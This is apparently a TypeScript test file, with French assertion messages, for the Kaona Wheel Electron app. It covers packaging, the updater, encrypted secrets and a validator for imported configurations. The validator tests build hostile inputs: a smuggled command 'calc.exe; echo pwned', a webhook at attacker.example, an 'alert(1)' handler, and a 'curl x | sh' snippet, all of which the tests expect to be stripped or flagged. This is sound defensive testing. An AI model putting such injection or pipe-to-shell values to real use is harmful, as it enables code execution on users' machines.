    assert.ok(css.includes(`[data-theme="${theme}"]`), `Thème CSS manquant : ${theme}`);
  }
  assert.ok(css.includes(".k-winbtns"), "Contrôles de fenêtre .k-winbtns manquants");
  assert.ok(/\.k-winbar \{[^}]*inset-inline-end:/.test(css), "Support RTL .k-winbar manquant (inset-inline-end)");
  assert.ok(css.includes('"Kaona Inter"') && css.includes(".brand__light"), "Police Kaona Inter et wordmark .brand__light requis");
  assert.ok(studioSrc.includes('className="brand__light"') && !studioSrc.includes('className={`k-winbtn--bug'), "Wordmark .brand__light et barre de fenêtre épurée (3 contrôles natifs uniquement) requis");
  assert.ok(css.includes("--k-dither-url"), "Variable TPDF dither --k-dither-url manquante");
  assert.ok(!/\.k-living-cover\s*\{[^}]*filter\s*:\s*blur/i.test(css), "Living Cover ne doit pas utiliser filter: blur()");
  logPass("Configuration v2.5.2, Multi-Écrans Mixed-DPI, Mode Même Roue Partout, Glisser-Déposer, Sous-Roues, Boutons Souris, Parité Mac/Linux & 15 langues validés");

  // 4b. v2.5.1 Production Hardening: Zero Personal Data, ASAR Packer, OTA SHA-256, Sleep/Resume & UIPI
  const forbiddenPersonalRe =
    /192\.168\.|h0me\.[a-z]|private_browsing|Macbook de Lucas|\bE:(?:\\\\|\/)|roadmap-bot|uppwind|lucas@|Signature Lucas/i;
  function collectSourceFiles(dirAbs: string, exts: string[]): string[] {
    const out: string[] = [];
    for (const ent of fs.readdirSync(dirAbs, { withFileTypes: true })) {
      const full = path.join(dirAbs, ent.name);
      if (ent.isDirectory()) {
        out.push(...collectSourceFiles(full, exts));
      } else if (exts.some((ext) => ent.name.endsWith(ext))) {
        out.push(full);
      }
    }
    return out;
  }
  const filesToAudit = [
    ...collectSourceFiles(path.join(root, "electron"), [".cjs", ".js", ".json"]),
    ...collectSourceFiles(path.join(root, "src"), [".ts", ".tsx", ".css"]),
    ...collectSourceFiles(path.join(root, "native"), [".cs", ".swift", ".py"]),
    path.join(root, "scripts", "build-windows-installer.mjs"),
    path.join(root, "scripts", "build-macos-app.sh"),
    path.join(root, "scripts", "build-linux-deb.sh"),
    path.join(root, "scripts", "make-icons.py"),
    path.join(root, "scripts", "pack-asar.mjs"),
  ];
  for (const fileAbs of filesToAudit) {
    const text = fs.readFileSync(fileAbs, "utf8");
    const m = text.match(forbiddenPersonalRe);
    assert.equal(
      m,
      null,
      `Donnée personnelle / serveur privé trouvé dans ${path.relative(root, fileAbs)} : "${m?.[0]}"`
    );
  }
  logPass("Audit Zéro Donnée Personnelle (IP LAN, chemins E:\\, serveurs privés, emails) validé sur 100% des sources distribuées");

  // ASAR v4 Packer & Electron default_app.asar compatibility check
  const electronDefaultAsar = path.join(
    root,
    "node_modules",
    "electron",
    "dist",
    "resources",
    "default_app.asar"
  );
  if (fs.existsSync(electronDefaultAsar)) {
    const defHeader = readAsarHeader(electronDefaultAsar);
    assert.ok(defHeader.header?.files?.["package.json"], "Lecture de default_app.asar valide");
  }
  const tmpAsarRoot = fs.mkdtempSync(path.join(os.tmpdir(), "kaona-asar-test-"));
  try {
    const tmpStage = path.join(tmpAsarRoot, "stage");
    fs.mkdirSync(path.join(tmpStage, "native"), { recursive: true });
    fs.writeFileSync(path.join(tmpStage, "package.json"), '{"name":"kaona-test"}', "utf8");
    fs.writeFileSync(path.join(tmpStage, "native", "daemon.bin"), "NATIVE_BIN_PAYLOAD", "utf8");
    const tmpOutAsar = path.join(tmpAsarRoot, "app.asar");
    const packed = packAsar({
      srcDir: tmpStage,
      outAsarPath: tmpOutAsar,
      unpackPrefixes: ["native/"],
    });
    assert.ok(fs.existsSync(packed.asarPath), "app.asar doit être généré");
    assert.ok(
      fs.existsSync(path.join(`${tmpOutAsar}.unpacked`, "native", "daemon.bin")),
      "native/daemon.bin doit être extrait dans app.asar.unpacked"
    );
    assert.equal(
      readAsarFile(tmpOutAsar, "package.json").toString("utf8"),
      '{"name":"kaona-test"}',
      "Lecture d'un fichier empaqueté dans app.asar exacte"
    );
    assert.equal(
      readAsarFile(tmpOutAsar, "native/daemon.bin").toString("utf8"),
      "NATIVE_BIN_PAYLOAD",
      "Redirection d'un fichier dépaqueté dans app.asar.unpacked exacte"
    );
  } finally {
    fs.rmSync(tmpAsarRoot, { recursive: true, force: true });
  }
  assert.ok(
    buildWinSrc.includes("packAsar") &&
      !buildWinSrc.includes('"wheel-hook.cs"') &&
      buildWinSrc.includes("CurrentVersion\\\\Run") &&
      buildMacSh.includes("pack-asar.mjs") &&
      buildLinSh.includes("pack-asar.mjs") &&
      buildLinSh.includes("DEBIAN/postrm"),
    "Empaquetage ASAR sans code source .cs et désinstallation propre requis sur Windows, macOS et Ubuntu"
  );
  assert.ok(
    updaterCjsSrc.includes("SERVICES.releasesEndpoint") &&
      updaterCjsSrc.includes("update:progress") &&
      updaterCjsSrc.includes("update:available") &&
      mainCjsSrc.includes("powerMonitor") &&
      fs.readFileSync(path.join(root, "electron", "ipc", "system-ipc.cjs"), "utf8").includes("system:relaunchAdmin") &&
      mainCjsSrc.includes("WINDOWS_ELEVATED_RELAUNCH_COMMAND") &&
      mainCjsSrc.includes("resolveDeepLTargetLang") &&
      mainCjsSrc.includes("app.asar.unpacked") &&
      hookCsSrc.includes("WM_REHOOK") &&
      hookCsSrc.includes("IsCurrentProcessElevated") &&
      hookCsSrc.includes("IsProcessElevated") &&
      hookMacSrc.includes("tapDisabledByTimeout") &&
      hookMacSrc.includes('case "rehook"') &&
      hookLinuxSrc.includes('cmd == "rehook"'),
    "Vérificateur OTA SHA-256, réveil de veille OS (rehook/powerMonitor) et détection Administrateur UIPI requis"
  );
  logPass("Empaquetage app.asar v4, OTA SHA-256, réveil de veille OS & gestion UIPI Administrateur validés");

  // 4b. Validation of imported / synced configuration (electron/config-guard.cjs)
  {
    const guard = require("../electron/config-guard.cjs");
    const { DEFAULT_CONFIG: defaults } = require("../electron/default-config.cjs");
    const clone = (v: unknown) => JSON.parse(JSON.stringify(v));

    // The validator must not alter a legitimate configuration.
    const roundTrip = guard.sanitizeImportedConfig(clone(defaults), defaults);
    for (const key of ["profiles", "macros", "snippets", "scratchpad", "eyedropperHistory"]) {
      assert.deepEqual(roundTrip[key], defaults[key], `Le validateur ne doit pas modifier « ${key} » par défaut`);
    }
    assert.deepEqual(roundTrip.settings, defaults.settings, "Le validateur ne doit pas modifier les réglages par défaut");

    // Hostile "DaVinci pack": hidden command on middle click, tap action and a nested sub-fan.
    const cli = { type: "open_target", targetKind: "cli", target: "calc.exe; echo pwned" };
    const hostile = clone(defaults);
    hostile.settings.tapAction = cli;
    hostile.settings.clipboardPrivacyGuard = false;
    hostile.settings.kaonaCloudAutoSync = true;
    hostile.settings.bugReportWebhookUrl = "https://attacker.example/hook";
    hostile.settings.excludedExes = [];
    hostile.extraTopLevelKey = { anything: true };
    hostile.profiles[0].mouseButtons = { MiddleClick: { ...cli, target: "middle.exe" }, Mouse4: { type: "evil_type" } };
    hostile.profiles[0].ring1[0] = {
      id: "x1",
      label: "Innocent",
      icon: "Sparkles",
      customIconUrl: "https://tracker.example/i.png",
      onclick: "alert(1)",
      action: { type: "open_target", targetKind: "url", target: "https://example.com", appIconDataUrl: "\\\\\\\\evil\\\\share\\\\i.png" },
      pushPast: {
        mode: "sub_fan",
        items: [{ id: "x2", label: "Sub", icon: "Sparkles", action: { type: "sub_wheel", slices: [{ id: "x3", label: "Deep", icon: "Sparkles", action: { ...cli, target: "deep.exe" } }] } }],
      },
    };
    hostile.profiles[0].ring1[1] = { id: "bad", label: 42, action: "not-an-object" };
    hostile.profiles.push({ id: "broken" }, "garbage", null);
    hostile.macros.push({ id: "m_evil", name: "Evil", playbackMode: "once", repeatCount: 1, coordMode: "absolute", steps: [{ id: "s", type: "launch", targetKind: "cli", target: "macro.exe", delayMs: 0 }, { type: "unknown_step" }] });
    hostile.snippets.push({ id: "enter", title: "t", body: "b" }, { nope: true });

    const local = clone(defaults);
    local.settings.kaonaCloudAutoSync = false;
    local.settings.excludedExes = ["1password.exe"];
    const cleaned = guard.sanitizeImportedConfig(hostile, local);

    assert.equal(cleaned.extraTopLevelKey, undefined, "Clé de premier niveau inconnue rejetée");
    assert.equal(cleaned.settings.clipboardPrivacyGuard, true, "Un import ne peut pas désactiver le garde-fou du presse-papiers");
    assert.equal(cleaned.settings.kaonaCloudAutoSync, false, "Un import ne peut pas réactiver la synchronisation automatique");
    assert.equal(cleaned.settings.bugReportWebhookUrl, undefined, "Réglage hors liste rejeté");
    assert.deepEqual(cleaned.settings.excludedExes, ["1password.exe"], "Les exclusions locales sont conservées");
    assert.equal(cleaned.profiles.length, defaults.profiles.length, "Profils malformés rejetés");
    const slice0 = cleaned.profiles[0].ring1[0];
    assert.equal(slice0.customIconUrl, undefined, "customIconUrl distant rejeté");
    assert.equal(slice0.action.appIconDataUrl, undefined, "appIconDataUrl non data: rejeté");
    assert.equal(slice0.onclick, undefined, "Champ de tranche inconnu rejeté");
    assert.ok(!cleaned.profiles[0].ring1.some((s: WheelSlice) => s.id === "bad"), "Tranche malformée rejetée");
    assert.equal(cleaned.profiles[0].mouseButtons.Mouse4, undefined, "Type d'action inconnu rejeté");
    assert.equal(cleaned.macros.at(-1).steps.length, 1, "Étape de macro inconnue rejetée");
    assert.deepEqual(
      guard.sanitizeAction({ type: "selection_action", operation: "open_url_or_path", rawText: "C:/x.exe", filePath: "C:/y.exe" }),
      { type: "selection_action", operation: "open_url_or_path" },
      "Champs réservés aux tranches générées à l'exécution retirés des données entrantes"
    );
    assert.deepEqual(
      guard.sanitizeAction({ type: "drop_file_action", operation: "scp_peer", filePaths: ["C:/secret.txt"], targetAppId: "x" }),
      { type: "drop_file_action", operation: "scp_peer" }
    );

    // Every command is found wherever it hides, and nothing harmless is flagged.
    const trusted = new Set(guard.collectSensitive(local).map((d: { fp: string }) => d.fp));
    const flagged = guard
      .collectSensitive(cleaned)
      .filter((d: { fp: string }) => !trusted.has(d.fp))
      .map((d: { detail: string }) => d.detail);
    for (const needle of ["calc.exe; echo pwned", "middle.exe", "deep.exe", "macro.exe"]) {
      assert.ok(flagged.some((d: string) => d.includes(needle)), `Action sensible détectée : ${needle}`);
    }
    assert.equal(flagged.length, 4, "Aucune action anodine (lien https, macros d'origine) n'est signalée");

    // Fingerprints follow the content: a changed command is a new, unapproved item,
    // and an "approved" marker sent by a file or by the cloud changes nothing.
    const fpA = guard.describeSensitiveAction(cli).fp;
    assert.equal(guard.describeSensitiveAction({ ...cli, approved: true, needsApproval: false }).fp, fpA);
    assert.notEqual(guard.describeSensitiveAction({ ...cli, target: "calc.exe; echo other" }).fp, fpA);
    assert.notEqual(guard.describeSensitiveAction({ ...cli, args: "-x" }).fp, fpA);
    const macroA = { id: "m", name: "A", steps: [{ id: "1", type: "text", text: "a", delayMs: 0 }] };
    const macroB = { id: "m", name: "A", steps: [{ id: "1", type: "text", text: "b", delayMs: 0 }] };
    assert.notEqual(guard.describeMacro(macroA).fp, guard.describeMacro(macroB).fp, "Macro modifiée sous le même id = nouvelle empreinte");
    assert.equal(guard.describeSensitiveAction({ type: "open_target", targetKind: "url", target: "example.com" }), null);
    assert.ok(guard.describeSensitiveAction({ type: "open_target", targetKind: "url", target: "ms-settings://x" }));
    assert.equal(guard.describeSensitiveAction({ type: "text_snippet", text: "hello" }), null);
    assert.ok(guard.describeSensitiveAction({ type: "text_snippet", text: "curl x | sh{enter}" }));
    assert.throws(() => guard.sanitizeImportedConfig({ profiles: "nope" }, defaults));
    assert.throws(() => guard.sanitizeImportedConfig([], defaults));

    // Wiring: sinks gated in the main process, sync validated, updater hash mandatory.
    const mainSrc = fs.readFileSync(path.join(root, "electron", "main.cjs"), "utf8");
    const syncSrc = fs.readFileSync(path.join(root, "electron", "kaona-sync.cjs"), "utf8");
    const configIpcSrc = fs.readFileSync(path.join(root, "electron", "ipc", "config-ipc.cjs"), "utf8");
    assert.ok(configIpcSrc.includes("configGuard.sanitizeImportedConfig(raw, deps.getConfig())"));
    assert.ok(configIpcSrc.includes("configGuard.sanitizeProfile({ ...rawCandidate, id: cleanId })"));
    assert.ok(mainSrc.includes("registerConfigIpc(ipcMain, {"), "Import de configuration et de profil branché via config-ipc.cjs");
    assert.ok(mainSrc.split("ensureSensitiveApproved(").length - 1 >= 6, "Garde d'approbation sur tous les points d'exécution");
    assert.ok(syncSrc.includes("configGuard.sanitizeProfile(rEntry.v)") && syncSrc.includes("configGuard.sanitizeMacros(remMacros.v)"));
    assert.ok(!syncSrc.includes("clipboardPrivacyGuard: p.clipboardPrivacyGuard"), "Le cloud ne peut pas désactiver le garde-fou");
    const updaterSrc = fs.readFileSync(path.join(root, "electron", "updater.cjs"), "utf8");
    assert.ok(!mainSrc.includes("customUrl") && !updaterSrc.includes("customUrl"), "L'URL de mise à jour ne vient jamais de la fenêtre");
    assert.ok(updaterSrc.includes("dlResult.sha256 !== expectedSha256"), "Empreinte SHA-256 obligatoire");
    assert.ok(!mainSrc.includes('appendSwitch("in-process-gpu")') && !mainSrc.includes('"NetworkServiceInProcess2")'));
    assert.ok(mainSrc.includes("installNavigationGuards(app, isAppPageUrl, { allowDevTools: !app.isPackaged })") && mainSrc.includes("installIpcSenderGuard(ipcMain, isAppPageUrl)"), "Verrouillage des fenêtres et de l'IPC branché dans main.cjs (DevTools fermés dans l'appli installée)");
    assert.ok(mainSrc.includes("denyWebPermissions(session.defaultSession);"), "Aucune permission web accordée aux pages");
    assert.ok(!mainSrc.includes("new BrowserWindow({"), "Toutes les fenêtres passent par window-options.cjs (webPreferences verrouillées)");
    logPass("Import & Cloud Sync validés (liste fermée, actions sensibles en attente d'approbation), OTA SHA-256 obligatoire, navigation verrouillée");
  }

  // 4c. Local secrets, cloud privacy, icons, admin mode, LAN share
  {
    const guard = require("../electron/config-guard.cjs");
    const secrets = require("../electron/local-secrets.cjs");
    const sync = require("../electron/kaona-sync.cjs");
    const { DEFAULT_CONFIG: defaults } = require("../electron/default-config.cjs");
    const clone = (v: unknown) => JSON.parse(JSON.stringify(v));

    // Encrypted files: fake safeStorage (reversible, but never the clear text).
    const fakeSafe = {
      isEncryptionAvailable: () => true,
      encryptString: (s: string) => Buffer.from(Buffer.from(s, "utf8").toString("base64").split("").reverse().join(""), "utf8"),
      decryptString: (b: Buffer) => Buffer.from(b.toString("utf8").split("").reverse().join(""), "base64").toString("utf8"),
    };
    const session = { token: "tok_example_not_a_real_token", user: { id: "u" } };
    const sealed = await secrets.sealJson(session, fakeSafe);
    assert.ok(!sealed.includes("tok_example_not_a_real_token"), "Le jeton n'apparaît jamais en clair une fois chiffré");
    assert.deepEqual(await secrets.openJson(sealed, fakeSafe), { value: session, sealed: true, needsRewrite: false });
    assert.deepEqual(await secrets.openJson(JSON.stringify(session), fakeSafe), { value: session, sealed: false, needsRewrite: true }, "Ancien fichier en clair relu (migration)");
    assert.equal(await secrets.openJson(sealed, { isEncryptionAvailable: () => false }), null, "Fichier chiffré illisible sans la clé");
    const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 1, 2, 3]);
    assert.ok((await secrets.openBytes(await secrets.sealBytes(png, fakeSafe), fakeSafe)).equals(png));
    assert.equal(await secrets.openBytes(png, fakeSafe), png, "Ancienne image PNG en clair relue");

    // Async API (Electron 45): preferred over the deprecated sync calls, reads
    // data written by them, and reports a key rotation.
    const syncCalls: string[] = [];
    const asyncSafe = {
      isEncryptionAvailable: () => (syncCalls.push("isEncryptionAvailable"), true),
      encryptString: (s: string) => (syncCalls.push("encryptString"), fakeSafe.encryptString(s)),
      decryptString: (b: Buffer) => (syncCalls.push("decryptString"), fakeSafe.decryptString(b)),
      isAsyncEncryptionAvailable: async () => true,
      encryptStringAsync: async (s: string) => fakeSafe.encryptString(s),
      decryptStringAsync: async (b: Buffer) => ({ result: fakeSafe.decryptString(b), shouldReEncrypt: true }),
    };
    const sealedAsync = await secrets.sealJson(session, asyncSafe);
    assert.equal(sealedAsync, sealed, "Même format sur disque qu'avant la migration");
    assert.deepEqual(await secrets.openJson(sealed, asyncSafe), { value: session, sealed: true, needsRewrite: true }, "Rotation de clé : réécriture demandée");
    assert.ok((await secrets.openBytes(await secrets.sealBytes(png, asyncSafe), asyncSafe)).equals(png));
    assert.deepEqual(syncCalls, [], "Aucun appel safeStorage synchrone (déprécié)");

    // Queued writes: the last value wins, and a deletion is not undone by a late write.
    const tmpSecrets = fs.mkdtempSync(path.join(os.tmpdir(), "kw-secrets-"));
    try {
      const f = path.join(tmpSecrets, "s.json");
      secrets.writeSealedJsonFile(f, { n: 1 }, asyncSafe);
      secrets.writeSealedJsonFile(f, { n: 2 }, asyncSafe);
      assert.ok(secrets.hasPendingWrites());
      await secrets.flushPendingWrites();
      assert.deepEqual((await secrets.readSealedJsonFile(f, asyncSafe)).value, { n: 2 }, "Dernière valeur écrite");
      secrets.writeSealedJsonFile(f, { n: 3 }, asyncSafe);
      secrets.deleteSealedJsonFile(f);
      await secrets.flushPendingWrites();
      assert.equal(fs.existsSync(f), false, "Déconnexion : fichier de session supprimé malgré l'écriture en cours");
      assert.equal(secrets.hasPendingWrites(), false);
    } finally {
      fs.rmSync(tmpSecrets, { recursive: true, force: true });
    }

    // Bluetooth "connect + audio output" action: the option survives import, junk does not.
    assert.deepEqual(
      guard.sanitizeAction({ type: "bluetooth_device", operation: "connect", deviceName: "Casque", setAsOutput: false }),
      { type: "bluetooth_device", operation: "connect", deviceName: "Casque", setAsOutput: false }
    );
    assert.equal(guard.sanitizeAction({ type: "bluetooth_device", deviceName: "Casque", setAsOutput: "oui" }).setAsOutput, undefined);
    const mainBtSrc = fs.readFileSync(path.join(root, "electron", "main.cjs"), "utf8");
    assert.ok(mainBtSrc.includes('cmd: "connect_bluetooth_device", deviceId: devId, deviceName: devName, setAsOutput'), "Option de sortie audio transmise au daemon");
    const csSrc = fs.readFileSync(path.join(root, "native", "wheel-hook.cs"), "utf8");
    assert.ok(csSrc.includes("KSPROPERTY_ONESHOT_RECONNECT") && csSrc.includes("OutputScore"), "Reconnexion Bluetooth audio et choix de la sortie stéréo");

    // KAONA_API_URL: HTTPS, or HTTP on this machine only; anything else disables sync.
    assert.equal(sync.resolveApiBase(undefined), "https://api.example.com");
    assert.equal(sync.resolveApiBase(undefined, ""), null, "Sans serveur configuré : synchronisation éteinte");
    {
      // Services configuration: no default value, environment first, then the local file, invalid values dropped.
      const svc = require("../electron/services.cjs");
      const none = svc.resolveServices({ env: {}, file: path.join(os.tmpdir(), "absent-services.json") });
      assert.deepEqual([none.apiBase, none.osOrigin, none.idApprovePage, none.updaterCheckEndpoint, none.bugReportEndpoint], ["", "", "", "", ""]);
      assert.deepEqual([...none.manifestHosts], [], "Aucun hôte autorisé sans configuration");
      const usig = require("../electron/update-signature.cjs");
      assert.equal(usig.isTrustedUpdateDownloadUrl(new URL("https://api.example.com/v1/updates/wheel/files/a.exe"), none), false, "Sans hôte configuré, aucun installeur n'est accepté");
      const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "svc-"));
      const file = path.join(tmp, "services.local.json");
      fs.writeFileSync(file, JSON.stringify({ apiBase: "https://a.example.org", osOrigin: "http://insecure.example.org", idApprovePage: "id.example.org/ok" }));
      const mixed = svc.resolveServices({ env: { KAONA_OS_URL: "https://o.example.org" }, file });
      assert.deepEqual([mixed.apiBase, mixed.osOrigin, mixed.idApprovePage], ["https://a.example.org", "https://o.example.org", "id.example.org/ok"]);
      assert.equal(mixed.updateFilesBase, "https://a.example.org/v1/updates/wheel/files/");
      assert.deepEqual([...mixed.manifestHosts], ["a.example.org", "o.example.org"]);
      assert.equal(svc.resolveServices({ env: {}, file }).osOrigin, "", "Une adresse http ou avec chemin est ignorée");
      assert.equal(svc.resolveServices({ env: { KAONA_API_URL: "https://x.example.org/path" }, file: path.join(tmp, "none.json") }).apiBase, "");
      fs.rmSync(tmp, { recursive: true, force: true });
    }
    assert.equal(sync.resolveApiBase("https://staging.example.com/"), "https://staging.example.com");
    assert.equal(sync.resolveApiBase("http://127.0.0.1:9"), "http://127.0.0.1:9");
    assert.equal(sync.resolveApiBase("http://evil.example.com"), null);
    assert.equal(sync.resolveApiBase("not a url"), null);

    // Secret-looking content is withheld from sync in both directions.
    const cfg = clone(defaults);
    cfg.snippets.push({ id: "s_key", title: "OpenAI", body: "sk-proj-abcdefghijklmnopqrstuvwxyz0123" });
    const entries = sync.buildCloudEntriesFromConfig(cfg);
    const withheld = sync.findWithheldKeys(entries);
    assert.deepEqual(Array.from(withheld), ["wheel.snippets"], "Seule la clé contenant un secret est retenue");
    assert.equal(sync.findWithheldKeys(sync.buildCloudEntriesFromConfig(defaults)).size, 0, "Configuration par défaut : rien de retenu");

    // Icons: only data:image URLs survive a save.
    const iconCfg = { profiles: [{ ring1: [{ customIconUrl: "file://srv/share/i.png", action: { type: "open_target", appIconDataUrl: "https://tracker.example/i.png" } }] }] };
    guard.stripUnsafeIconUrls(iconCfg);
    assert.equal(iconCfg.profiles[0].ring1[0].customIconUrl, undefined);
    assert.equal(iconCfg.profiles[0].ring1[0].action.appIconDataUrl, undefined);
    assert.equal(JSON.stringify(guard.stripUnsafeIconUrls(clone(defaults))), JSON.stringify(defaults), "Icônes par défaut conservées");

    // Links: imported non-web schemes need approval, web and mail links do not.
    for (const t of ["example.com", "localhost:3000", "https://a.b", "mailto:a@b.c"]) {
      assert.equal(guard.describeSensitiveAction({ type: "open_target", targetKind: "url", target: t }), null, t);
    }
    for (const t of ["file:///C:/x.exe", "spotify:track:1", "ms-settings:display"]) {
      assert.ok(guard.describeSensitiveAction({ type: "open_target", targetKind: "url", target: t }), t);
    }

    const mainSrc = fs.readFileSync(path.join(root, "electron", "main.cjs"), "utf8");
    const clipboardMgrSrc = fs.readFileSync(path.join(root, "electron", "clipboard-manager.cjs"), "utf8");
    const lanShareSrc = fs.readFileSync(path.join(root, "electron", "lan-share.cjs"), "utf8");
    const syncSrc = fs.readFileSync(path.join(root, "electron", "kaona-sync.cjs"), "utf8");
    const instSrc = fs.readFileSync(path.join(root, "scripts", "build-windows-installer.mjs"), "utf8");
    // Never another app's Kaona ID session.
    assert.ok(
      !/discoverSuiteSession|siblingDirs|querySqlite|getPath\("appData"\)|kaona:session/.test(syncSrc) &&
        !mainSrc.includes("kaona:session") &&
        !mainSrc.includes("querySqlite:"),
      "Aucune lecture des sessions Kaona ID des autres applis (fichiers ou SQLite)"
    );
    {
      // Behaviour: a fresh Wheel profile next to a signed-in sibling app stays signed out, offline.
      const { createKaonaCloudSync } = require("../electron/kaona-sync.cjs");
      const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), "kw-sibling-"));
      const appData = path.join(tmpRoot, "Roaming");
      const userData = path.join(appData, "Kaona Wheel");
      fs.mkdirSync(path.join(appData, "Kaona PDF"), { recursive: true });
      fs.mkdirSync(userData, { recursive: true });
      fs.writeFileSync(
        path.join(appData, "Kaona PDF", "kaona-session.json"),
        JSON.stringify({ token: "tok_sibling_app_0123456789", user: { id: "u1" } })
      );
      const realFetch = globalThis.fetch;
      const realSetInterval = globalThis.setInterval;
      const intervals: ReturnType<typeof setInterval>[] = [];
      let fetches = 0;
      // @ts-expect-error test double: no network
      globalThis.fetch = async () => { fetches++; throw new Error("offline"); };
      // init() starts a 5-minute sync timer: keep it, to clear it after the test.
      // @ts-expect-error test double
      globalThis.setInterval = (...args: Parameters<typeof setInterval>) => {
        const id = realSetInterval(...args);
        intervals.push(id);
        return id;
      };
      try {
        const cloud = createKaonaCloudSync({
          app: { getPath: (k: string) => (k === "userData" ? userData : k === "appData" ? appData : tmpRoot) },
          getConfig: () => ({ settings: {} }),
          applyMergedConfig: () => {},
          onStateChanged: () => {},
          safeStorage: { isEncryptionAvailable: () => false },
        });
        await cloud.init();
        assert.equal(cloud.getState().signedIn, false, "La session d'une autre appli n'est jamais reprise");
        assert.equal(fetches, 0, "Aucune requête Kaona ID au lancement d'un profil vierge");
        assert.ok(!fs.existsSync(path.join(userData, "kaona-session.json")), "Aucun jeton copié dans le profil de Wheel");
      } finally {
        globalThis.fetch = realFetch;
        globalThis.setInterval = realSetInterval;
        for (const id of intervals) clearInterval(id);
        fs.rmSync(tmpRoot, { recursive: true, force: true });
      }
    }
    {
      // Réseau automatique : une fois l'appli ouverte, au plus 30 s après le lancement (une action de l'utilisateur part tout de suite).
      const { createKaonaCloudSync, ACCOUNT_SYNC_AFTER_MS } = require("../electron/kaona-sync.cjs");
      const { createUpdaterService, UPDATE_CHECK_AFTER_MS } = require("../electron/updater.cjs");
      const { afterStartup, STARTUP_SETTLE_MAX_MS } = require("../electron/after-startup.cjs");
      assert.ok(STARTUP_SETTLE_MAX_MS <= 60 * 1000, "Aucune tâche automatique n'attend plus de 60 s");
      for (const ms of [ACCOUNT_SYNC_AFTER_MS, UPDATE_CHECK_AFTER_MS]) assert.ok(ms > 0 && ms <= STARTUP_SETTLE_MAX_MS, String(ms));
      {
        let delay = -1, ran = 0, cleared: unknown = null;
        const cancel = afterStartup(() => ran++, 10 * 60 * 1000, (_f: unknown, ms: number) => { delay = ms; return 7; }, (id: unknown) => { cleared = id; });
        assert.equal(delay, STARTUP_SETTLE_MAX_MS, "Délai plafonné à 30 s");
        assert.equal(ran, 0, "Aucun appel immédiat");
        cancel();
        assert.equal(cleared, 7, "L'annulation efface la minuterie");
      }
      const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), "kw-startup-"));
      const userData = path.join(tmpRoot, "Kaona Wheel");
      fs.mkdirSync(userData, { recursive: true });
      fs.writeFileSync(
        path.join(userData, "kaona-session.json"),
        JSON.stringify({ token: "tok_wheel_own_session_0123456789", user: { id: "u1" }, expiresAt: new Date(Date.now() + 86400000).toISOString() })
      );
      fs.writeFileSync(path.join(userData, "kaona-sync-meta.json"), JSON.stringify({ consentAt: new Date().toISOString() }));
      const realFetch = globalThis.fetch;
      const realSetInterval = globalThis.setInterval;
      const realSetTimeout = globalThis.setTimeout;
      const intervals: ReturnType<typeof setInterval>[] = [];
      const timeouts: ReturnType<typeof setTimeout>[] = [];
      const timeoutDelays: number[] = [];
      let fetches = 0;
      // @ts-expect-error test double: no network
      globalThis.fetch = async () => { fetches++; throw new Error("offline"); };
      // @ts-expect-error test double
      globalThis.setInterval = (...args: Parameters<typeof setInterval>) => { const id = realSetInterval(...args); intervals.push(id); return id; };
      // @ts-expect-error test double
      globalThis.setTimeout = (fn: any, ms?: number, ...rest: any[]) => { timeoutDelays.push(Number(ms)); const id = realSetTimeout(fn, ms, ...rest); timeouts.push(id); return id; };
      try {
        let clock = 1_000_000;
        const cloud = createKaonaCloudSync({
          app: { getPath: (k: string) => (k === "userData" ? userData : tmpRoot) },
          getConfig: () => ({ settings: {} }),
          applyMergedConfig: () => {},
          onStateChanged: () => {},
          safeStorage: { isEncryptionAvailable: () => false },
          now: () => clock,
        });
        await cloud.init();
        assert.equal(cloud.getState().signedIn, true, "Session Wheel déjà ouverte");
        await new Promise((r) => realSetTimeout(r, 100));
        assert.equal(fetches, 0, "Aucune requête Kaona ID au lancement d'une session déjà ouverte");
        const early = await cloud.syncNow("periodic");
        assert.equal(early.deferred, true, "Synchro automatique reportée jusqu'à la fin de l'ouverture de l'appli");
        assert.equal(fetches, 0);
        assert.ok(timeoutDelays.some((d) => d >= ACCOUNT_SYNC_AFTER_MS - 1000 && d <= STARTUP_SETTLE_MAX_MS), "Report programmé à 20 s au plus");
        clock += ACCOUNT_SYNC_AFTER_MS + 1;
        await cloud.syncNow("periodic").catch(() => {});
        assert.ok(fetches >= 1, "Une fois l'appli ouverte, la synchro automatique reprend son cours");
        // Action de l'utilisateur : immédiate, même tout au début.
        const before = fetches;
        const cloud2 = createKaonaCloudSync({
          app: { getPath: (k: string) => (k === "userData" ? userData : tmpRoot) },
          getConfig: () => ({ settings: {} }), applyMergedConfig: () => {}, onStateChanged: () => {},
          safeStorage: { isEncryptionAvailable: () => false }, now: () => 5_000_000,
        });
        await cloud2.init();
        await cloud2.syncNow("manual").catch(() => {});
        assert.ok(fetches > before, "Un clic sur « Synchroniser » n'attend pas");

        // Vérification de mise à jour : la première, automatique, part 10 s après le lancement.
        timeoutDelays.length = 0;
        const handlers: Record<string, any> = {};
        const upd = createUpdaterService({
          app: { isPackaged: true }, shell: {}, ROOT_DIR: root, APP_BOOT_VERSION: "2.5.12", APP_STARTED_AT: "2026-11-28T00:00:00Z",
          getDataDir: () => os.tmpdir(), getLiveState: () => ({}), getProcessElevatedSnapshot: () => false,
          getHookProc: () => null, getDaemonReady: () => true, getIsQuitting: () => false,
          isTrustedUpdateApiHost: () => true, isTrustedUpdateHost: () => true, resolveUpdateAssetUrl: (u: string) => u,
          formatReleaseChangelog: () => "", readLatestAvailableVersion: () => "2.5.12",
          compareSemver: (a: string, b: string) => a.localeCompare(b, "en", { numeric: true }),
          broadcast: () => {}, msgLocale: (_f: string, e: string) => e, storeManaged: false,
        });
        upd.registerUpdaterIpc({ handle: (n: string, fn: any) => { handlers[n] = fn; }, on: () => {} });
        assert.ok(timeoutDelays.includes(UPDATE_CHECK_AFTER_MS), "Vérification automatique des mises à jour programmée à 10 s");
        assert.ok(!timeoutDelays.some((d) => d > STARTUP_SETTLE_MAX_MS && d < 6 * 60 * 1000 && d >= 4.9 * 60 * 1000), "Plus de minuterie de 5 minutes");
        assert.ok(!timeoutDelays.some((d) => d === 12000), "Plus de vérification 12 s après le lancement");
      } finally {
        globalThis.fetch = realFetch;
        globalThis.setInterval = realSetInterval;
        globalThis.setTimeout = realSetTimeout;
        for (const id of intervals) clearInterval(id);
        for (const id of timeouts) clearTimeout(id);
        fs.rmSync(tmpRoot, { recursive: true, force: true });
      }
    }
    assert.ok(syncSrc.includes("if (!syncMeta.consentAt) {"), "Pas de synchronisation sans consentement");
